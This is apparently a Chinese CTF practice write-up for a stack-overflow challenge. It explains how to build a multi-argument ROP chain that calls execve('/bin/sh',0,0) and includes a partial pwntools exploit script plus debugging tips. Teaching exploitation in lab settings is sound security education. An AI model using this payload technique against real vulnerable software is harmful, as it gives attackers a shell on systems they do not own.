## 03_ROP_chain 栈溢出 + ROP 练习

### 题目定位

- **类型**：栈溢出 + 纯 ROP 链（多参数函数调用）。
- **目标**：在无 `system`/无 `/bin/sh` 字符串的情况下，通过 ROP 链调用 `execve("/bin/sh", 0, 0)`。

### 题目设定（抽象描述）

- 程序：
  - 提供一个存在溢出的读入函数 `vuln()`。
  - 没有现成的 `system`、`win` 函数可用。
  - 打开了 NX，栈不可执行。
  - 非 PIE，程序基址固定。
- 提供的 libc 中有 `execve` 和 `/bin/sh` 字符串。
- 给定足够的 gadget（例如 `pop rdi; ret`, `pop rsi; ret`, `pop rdx; ret`）。

保护信息（典型设置）：

- Canary：Disabled
- NX：Enabled
- PIE：Disabled
- ASLR：Enabled（系统级）

### 解题思路总览

1. 与 ret2libc 类似，先通过 ROP 泄露 libc 地址，计算 libc 基址。
2. 根据 libc 基址计算：
   - `execve_addr`
   - `binsh_addr = "/bin/sh"` 地址
3. 利用 gadget 设置 3 个参数：
   - `rdi = binsh_addr`
   - `rsi = 0`
   - `rdx = 0`
4. 将返回地址改为 `execve_addr`，完成 `execve("/bin/sh", NULL, NULL)` 调用。

### 关键细节

#### 1. execve 调用约定（x86_64）

```c
int execve(const char *filename, char *const argv[], char *const envp[]);
```

在 System V AMD64 ABI 下：

- `rdi = filename`（这里为 `"/bin/sh"` 地址）
- `rsi = argv`（可以为 0）
- `rdx = envp`（可以为 0）

#### 2. 典型 ROP 链结构

假设已得到：

- `pop_rdi_ret`
- `pop_rsi_ret`
- `pop_rdx_ret`
- `execve_addr`
- `binsh_addr`

则最终 ROP 链：

```text
payload = padding
        + p64(pop_rdi_ret)
        + p64(binsh_addr)
        + p64(pop_rsi_ret)
        + p64(0)
        + p64(pop_rdx_ret)
        + p64(0)
        + p64(execve_addr)
```

### 与 02_ret2libc 的差异

- 02 中直接调用的是 `system("/bin/sh")`，只需要设置一个参数 `rdi`。
- 本题需要设置 `rdi/rsi/rdx` 三个参数，完整展示多参数 ROP 链构造。
- 若系统未提供 `system`，但提供 `execve`，这种方式更加通用。

### pwntools 脚本骨架（核心片段）

```python
from pwn import *

context.binary = elf = ELF('./pwn')
libc = ELF('./libc.so.6')
context.arch = 'amd64'

offset_ret = 0x88

rop = ROP(elf)
pop_rdi_ret = rop.find_gadget(['pop rdi', 'ret']).address
pop_rsi_ret = rop.find_gadget(['pop rsi', 'ret']).address
pop_rdx_ret = rop.find_gadget(['pop rdx', 'ret']).address

# 假设已通过前置步骤求出 libc_base
libc_base   = ...
execve_addr = libc_base + libc.symbols['execve']
binsh_addr  = libc_base + next(libc.search(b'/bin/sh'))

payload  = b'A' * offset_ret
payload += p64(pop_rdi_ret) + p64(binsh_addr)
payload += p64(pop_rsi_ret) + p64(0)
payload += p64(pop_rdx_ret) + p64(0)
payload += p64(execve_addr)
```

### 总结要点

- 通过本练习，可以牢固掌握多参数 ROP 的写法。
- 思想与 02_ret2libc 相同，只是将「一次参数设置 + system」推广到「多次参数设置 + 任意函数」。

### 常见坑 / 细节补充

- **1. gadget 不完整**
  - 有些程序里没有单独的 `pop rdx ; ret`，只能用更复杂的 gadget（例如 `pop rdx ; pop rbx ; ret`），这时需要在栈上额外放一个占位值给 `rbx`；
  - 写 ROP 时要逐条对照反汇编确认 gadget 的真实指令序列。

- **2. execve 与 system 的选择**
  - 如果 libc 里有 `system` 和 `"/bin/sh"`，调用 `system("/bin/sh")` 更简单；
  - 当 `system` 不可用或题目有额外限制时，调用 `execve("/bin/sh", 0, 0)` 是更通用的方式。

- **3. 多参数 ROP 的调试顺序**
  - 建议先只设置一个参数，验证程序是否能成功调用函数（例如把 `execve` 改成某个不会崩溃的函数），再逐步补齐其他参数；
  - 出现崩溃时，优先检查：参数顺序是否对、每个 gadget 消耗的栈槽数量是否计算正确。

